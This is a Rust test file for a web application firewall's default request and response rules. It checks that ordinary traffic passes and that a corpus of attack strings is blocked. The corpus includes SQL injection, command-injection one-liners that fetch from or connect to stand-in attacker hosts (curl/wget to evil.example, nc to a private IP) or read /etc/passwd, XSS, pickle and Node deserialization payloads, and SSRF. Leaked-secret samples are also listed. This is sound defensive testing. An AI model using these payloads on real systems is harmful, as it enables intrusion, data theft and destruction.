use super::*;

fn default_rule_set() -> RuleSet {
    let files = vec![
        (
            PathBuf::from("request.yaml"),
            include_bytes!("../../rules/request.yaml").to_vec(),
        ),
        (
            PathBuf::from("response.yaml"),
            include_bytes!("../../rules/response.yaml").to_vec(),
        ),
    ];
    let mut rules = RuleSet::default();
    rules.extend(&files, &mut HashMap::new(), false).unwrap();
    rules
}

#[test]
fn default_rules_accept_opaque_signatures_in_login_requests() {
    let rules = default_rule_set();
    let categories = HashMap::new();
    let signature = URL_SAFE_NO_PAD.encode([0xff, 0, 0x81, 0x02, 0x06, 0x93].repeat(5));
    let credential = format!("header.payload.{signature}");

    let mut headers = HeaderMap::new();
    headers.insert(
        http::header::COOKIE,
        format!("session={credential}").parse().unwrap(),
    );
    let uri: Uri = "/".parse().unwrap();
    let scope = Scope::new(&categories, &[], &Method::GET, uri.path());
    assert!(rules.request_head(&uri, &headers, &scope).is_none());

    let uri: Uri = "/auth/signin".parse().unwrap();
    let scope = Scope::new(&categories, &[], &Method::POST, uri.path());
    let body = serde_json::json!({"credential": credential}).to_string();
    assert!(
        rules
            .request_sample(
                &uri,
                &HeaderMap::new(),
                body.as_bytes(),
                "application/json",
                &scope,
            )
            .is_none()
    );
    assert!(
        rules
            .request_body_window(body.as_bytes(), "application/json", &scope)
            .is_none()
    );
}

#[test]
fn default_null_byte_rule_still_checks_textual_request_data() {
    let rules = default_rule_set();
    let categories = HashMap::new();
    let uri: Uri = "/api/files".parse().unwrap();
    let scope = Scope::new(&categories, &[], &Method::POST, uri.path());
    let encoded_text = STANDARD.encode(b"document-name\0suffix");
    let body = serde_json::json!({"name": encoded_text}).to_string();
    for matched in [
        rules.request_sample(
            &uri,
            &HeaderMap::new(),
            body.as_bytes(),
            "application/json",
            &scope,
        ),
        rules.request_body_window(body.as_bytes(), "application/json", &scope),
        rules.request_body(br#"{"name":"document%00name"}"#, "application/json", &scope),
    ] {
        assert_eq!(matched.unwrap().name, "traversal-null-byte");
    }
}

#[test]
fn default_rule_corpus_allows_normal_web_flows_and_blocks_attacks() {
    let rules = default_rule_set();
    let categories = HashMap::new();
    let headers = HeaderMap::new();
    let benign_requests = [
        ("GET", "/", "", "", ""),
        (
            "GET",
            "/search",
            "q=choose+your+plan&sort=updated_at",
            "",
            "",
        ),
        (
            "POST",
            "/api/orders",
            "",
            r#"{"product":"pro","note":"Please select a delivery window","quantity":2}"#,
            "application/json",
        ),
        (
            "POST",
            "/api/comments",
            "",
            r#"{"text":"I compared union plans and chose the annual option."}"#,
            "application/json",
        ),
        (
            "POST",
            "/api/comments",
            "",
            r#"{"text":"The extractvalue and updatexml functions process XML data."}"#,
            "application/json",
        ),
        (
            "POST",
            "/api/comments",
            "",
            r#"{"text":"Command documentation lists bash, -c, and powershell flags."}"#,
            "application/json",
        ),
        (
            "POST",
            "/api/comments",
            "",
            r#"{"text":"Pickle GLOBAL opcodes can refer to Python modules and functions."}"#,
            "application/json",
        ),
        (
            "POST",
            "/api/comments",
            "",
            r#"{"text":"LDAP filter examples use (uid=*), and HTTP/1.1 is a protocol version."}"#,
            "application/json",
        ),
        (
            "POST",
            "/api/comments",
            "",
            r#"{"text":"Node.js JSON serialization handles ordinary nested objects."}"#,
            "application/json",
        ),
        (
            "POST",
            "/api/comments",
            "",
            r#"{"text":"The template displays {{customerName}}; the arithmetic result is 7 * 7."}"#,
            "application/json",
        ),
        ("GET", "/search", "q=foo%20%27bar%27", "", ""),
        ("GET", "/assets/app.js", "v=2026.11.30", "", ""),
    ];
    for (method, path, query, body, media) in benign_requests {
        let method = Method::from_bytes(method.as_bytes()).unwrap();
        let scope = Scope::new(&categories, &[], &method, path);
        let uri = format!("{path}?{query}").parse().unwrap();
        let matched = rules.request_sample(&uri, &headers, body.as_bytes(), media, &scope);
        assert!(
            matched.is_none(),
            "benign {method} {uri} matched {:?}",
            matched.map(|rule| &rule.name)
        );
    }

    let attacks = [
        (
            "/search",
            Some("q=1%20%3D%201%20OR%201"),
            "",
            "",
            "sqli-union-select",
        ),
        (
            "/search",
            Some("q=1%27%20UNION%20SELECT%20password%20FROM%20users"),
            "",
            "",
            "sqli-union-select",
        ),
        (
            "/api/search",
            None,
            r#"{"filter":"extractvalue(1,concat(0x7e,version()))"}"#,
            "application/json",
            "sqli-error-based-xml",
        ),
        (
            "/api/tools",
            None,
            r#"{"cmd":"powershell -EncodedCommand YwBhAGwAYwA="}"#,
            "application/json",
            "cmdi-shell-interpreter",
        ),
        (
            "/api/import",
            None,
            r#"{"payload":"cos\nsystem\n(S'id'\ntR."}"#,
            "application/json",
            "deserialization-python-pickle",
        ),
        (
            "/api/directory/search",
            None,
            r#"{"filter":"*)(|(uid=*))"}"#,
            "application/json",
            "ldap-filter-injection",
        ),
        (
            "/api/proxy",
            None,
            r#"{"payload":"GET /admin HTTP/1.1\r\nHost: internal\r\n\r\n"}"#,
            "application/json",
            "http-request-smuggling",
        ),
        (
            "/api/import",
            None,
            r#"{"payload":"_$$ND_FUNC$$_"}"#,
            "application/json",
            "deserialization-nodejs-function",
        ),
        (
            "/api/import",
            None,
            r#"{"payload":"XyQkTkRfRlVOQyQkXw=="}"#,
            "application/json",
            "deserialization-nodejs-function",
        ),
        (
            "/api/render",
            None,
            r#"{"template":"{{7*7}}"}"#,
            "application/json",
            "template-injection-expression",
        ),
        (
            "/api/comments",
            None,
            r#"{"text":"<img src=x onerror=alert(1)>"}"#,
            "application/json",
            "xss-event-handler",
        ),
        (
            "/api/import",
            None,
            r#"{"url":"http://127.0.0.1/admin"}"#,
            "application/json",
            "ssrf-local-target",
        ),
    ];
    for (path, query, body, media, expected) in attacks {
        let method = if body.is_empty() {
            Method::GET
        } else {
            Method::POST
        };
        let scope = Scope::new(&categories, &[], &method, path);
        let uri = match query {
            Some(query) => format!("{path}?{query}").parse().unwrap(),
            None => path.parse().unwrap(),
        };
        let matched = rules.request_sample(&uri, &headers, body.as_bytes(), media, &scope);
        assert_eq!(matched.map(|rule| rule.name.as_str()), Some(expected));
    }

    let response_scope = Scope::new(&categories, &[], &Method::GET, "/api/orders");
    assert_eq!(
        rules
            .response_body(
                500,
                b"SQLSTATE[42000]: syntax error at or near SELECT",
                &response_scope
            )
            .map(|rule| rule.name.as_str()),
        Some("leak-sql-error")
    );
    assert_eq!(
        rules
            .response_body(
                200,
                b"AWS_SECRET_ACCESS_KEY=example-secret-value",
                &response_scope
            )
            .map(|rule| rule.name.as_str()),
        Some("leak-dotenv")
    );
    assert!(
        rules
            .response_body(
                500,
                b"Request failed. Please try again later.",
                &response_scope
            )
            .is_none()
    );
}

#[test]
fn default_response_rules_have_a_bounded_width_and_still_find_leaks() {
    let rules = default_rule_set();
    // Streaming responses are only inspectable in block mode with a known width.
    let width = rules.max_response_body_match_bytes().expect("bounded");
    assert!(width <= 8 * 1024, "{width}");
    let categories = HashMap::new();
    let scope = Scope::decoded(&categories, &[], "GET", "/");
    let long = "a".repeat(300);
    let samples = [
        "You have an error in your SQL syntax near 'x'".to_owned(),
        "Traceback (most recent call last):".to_owned(),
        "at com.example.shop.Cart.add(Cart.java:42)".to_owned(),
        format!("at Object.<anonymous> (/srv/{long}/app.js:10:15)"),
        "goroutine 17 [running]:".to_owned(),
        "System.NullReferenceException: object".to_owned(),
        "app/models/user.rb:12:in `save'".to_owned(),
        format!("-----BEGIN RSA PRIVATE KEY-----\\n\\n  MIIE{long}"),
        format!("-----BEGIN OPENSSH PRIVATE KEY-----\n{long}"),
        "APP_DB_PASSWORD = supersecretvalue".to_owned(),
        "AWS_SESSION_TOKEN: FwoGZXIvYXdzEXAMPLE".to_owned(),
        "AKIAIOSFODNN7EXAMPLE".to_owned(),
        format!("ghp_{long}"),
        format!("glpat-{long}"),
        format!("xoxb-{long}"),
        format!("sk_live_{long}"),
    ];
    for sample in &samples {
        assert!(
            rules
                .response_body_media(200, sample.as_bytes(), "text/plain", &scope)
                .is_some(),
            "{sample}"
        );
    }
    for benign in [
        "data: {\"status\":\"look at the docs\"}",
        "The DB_PASSWORD setting is required.",
        "sk_live_short",
    ] {
        assert!(
            rules
                .response_body_media(200, benign.as_bytes(), "text/plain", &scope)
                .is_none(),
            "{benign}"
        );
    }
}

#[test]
fn narrowed_default_rules_keep_attack_variants_and_allow_ordinary_text() {
    let rules = default_rule_set();
    let categories = HashMap::new();
    let headers = HeaderMap::new();
    let encode = |value: &str| {
        value
            .bytes()
            .map(|byte| format!("%{byte:02X}"))
            .collect::<String>()
    };
    let blocked = |uri: &str, body: &str| {
        let method = if body.is_empty() {
            Method::GET
        } else {
            Method::POST
        };
        let uri: Uri = uri.parse().unwrap();
        let scope = Scope::new(&categories, &[], &method, uri.path());
        rules
            .request_sample(&uri, &headers, body.as_bytes(), "application/json", &scope)
            .map(|rule| rule.name.as_str())
    };
    let attacks = [
        // time based SQL injection
        "1 AND SLEEP(5)",
        "1' AND sleep (5)-- -",
        "1 OR SLEEP(0.5)",
        "1 and sleep (if(1=1,5,0))",
        "(SELECT pg_sleep(5))",
        "1 AND BENCHMARK(1000000,MD5(1))",
        "1;WAITFOR DELAY '0:0:5'",
        // stacked queries
        "1; DROP TABLE users",
        "x'; drop database app --",
        "1;select * from users",
        "1; SELECT password FROM users",
        "1;select null,null",
        "1; select 1",
        "1;select pg_sleep(5)",
        "1;select @@version",
        "1; SELECT user()--",
        "1; delete from users",
        "1; update users set role='admin'",
        "1; insert into users values(1)",
        "1; truncate table logs",
        "1; alter table users add x int",
        "1; create table x(id int)",
        // command chaining
        ";id",
        "; id",
        "x;ls",
        "; ls -la",
        "|| id",
        "|cat /etc/passwd",
        "| cat flag.txt",
        "; cat flag",
        "; cat<flag",
        "$(whoami)",
        "$(id)",
        "`id`",
        "| bash",
        "|sh",
        "; sh /tmp/x.sh",
        "&& curl http://evil.example/x",
        "; wget evil.example/x",
        "| nc 10.0.0.1 4444",
        "; rm -rf /tmp/x",
        "; ping -c 4 evil.example",
        "; uname -a",
        "; python -c 'import os'",
        "| perl -e 'x'",
        "; php /tmp/x.php",
        "; node /tmp/a.js",
        "; powershell -enc AAAA",
        "; cmd.exe /c dir",
        // script URIs
        "javascript:alert(1)",
        "javascript: alert(1)",
        "JaVaScRiPt :alert(1)",
        "javascript:\nalert(1)",
        "javascript: void(0)",
        "javascript: window.location='x'",
        "javascript: document.cookie",
        "javascript://%0aalert(1)",
        "vbscript:msgbox(1)",
        // comment terminators
        "admin'--",
        "admin' --",
        "admin'#",
        "admin' #",
        "' --",
        "1\" #",
        "admin\"--",
    ];
    let missed: Vec<_> = attacks
        .iter()
        .filter(|attack| blocked(&format!("/page?q={}", encode(attack)), "").is_none())
        .collect();
    assert!(missed.is_empty(), "attacks no longer blocked: {missed:#?}");
    let sensitive_files = [
        "/backup.sql",
        "/backup.zip",
        "/backup2024.zip",
        "/db.sql",
        "/dump.sql",
        "/mysql-dump.sql.gz",
        "/database.tar.gz",
        "/db_backup_2024.7z",
        "/site.tar.gz",
        "/www.zip",
        "/wwwroot.zip",
        "/public_html.rar",
        "/source.tar",
        "/old.zip",
        "/data.db",
        "/config.php.bak",
        "/index.php.old",
        "/.index.php.swp",
    ];
    let missed: Vec<_> = sensitive_files
        .iter()
        .filter(|path| blocked(path, "").is_none())
        .collect();
    assert!(missed.is_empty(), "files no longer blocked: {missed:#?}");

    let mut false_positives = Vec::new();
    for text in [
        "How much should adults sleep (per night)?",
        "Open the menu; select a size and continue.",
        "Archive the mail; delete the draft.",
        "Skills: Java | Python | Node",
        "plan | id | price",
        "JavaScript: The Good Parts",
        "Read \"Chapter 1\" # notes",
    ] {
        let body = serde_json::json!({ "text": text }).to_string();
        if let Some(rule) = blocked("/api/comments", &body) {
            false_positives.push(format!("{text} -> {rule}"));
        }
    }
    for path in [
        "/files/report.zip",
        "/downloads/setup.tar.gz",
        "/export/data.sql",
        "/releases/website-assets.zip",
    ] {
        if let Some(rule) = blocked(path, "") {
            false_positives.push(format!("{path} -> {rule}"));
        }
    }
    assert!(
        false_positives.is_empty(),
        "false positives: {false_positives:#?}"
    );
}

#[test]
fn exclusions_preserve_unrelated_inputs_and_response_scopes() {
    let files = vec![
        (
            PathBuf::from("request.yml"),
            br#"version: 1
kind: request
patterns:
  - {name: fixture, category: test, targets: [query, body], pattern: MARKER}
"#
            .to_vec(),
        ),
        (
            PathBuf::from("response.yml"),
            br#"version: 1
kind: response
patterns:
  - {name: response-fixture, category: test, min_status: 400, pattern: MARKER}
"#
            .to_vec(),
        ),
    ];
    let mut rules = RuleSet::default();
    rules.extend(&files, &mut HashMap::new(), false).unwrap();
    let exclusions: Vec<Exclusion> = serde_yaml::from_str(
        "- {path: '^/form$', methods: [post], targets: [body], rules: [fixture]}",
    )
    .unwrap();
    let categories = HashMap::new();
    let scope = Scope::new(&categories, &exclusions, &Method::POST, "/form");
    assert!(!rules.has_request_body_rules(&scope));
    assert!(
        rules
            .request_head(
                &"/form?q=MARKER".parse().unwrap(),
                &HeaderMap::new(),
                &scope
            )
            .is_some()
    );
    assert!(rules.response_body(500, b"MARKER", &scope).is_some());
    let scope = Scope::new(&categories, &exclusions, &Method::PUT, "/form");
    assert!(
        rules
            .request_body(b"MARKER", "text/plain", &scope)
            .is_some()
    );
    let categories = HashMap::from([("test".into(), false)]);
    let scope = Scope::new(&categories, &[], &Method::GET, "/form");
    assert!(!rules.has_request_body_rules(&scope));
    assert!(!rules.has_response_rules(500, &scope));
}
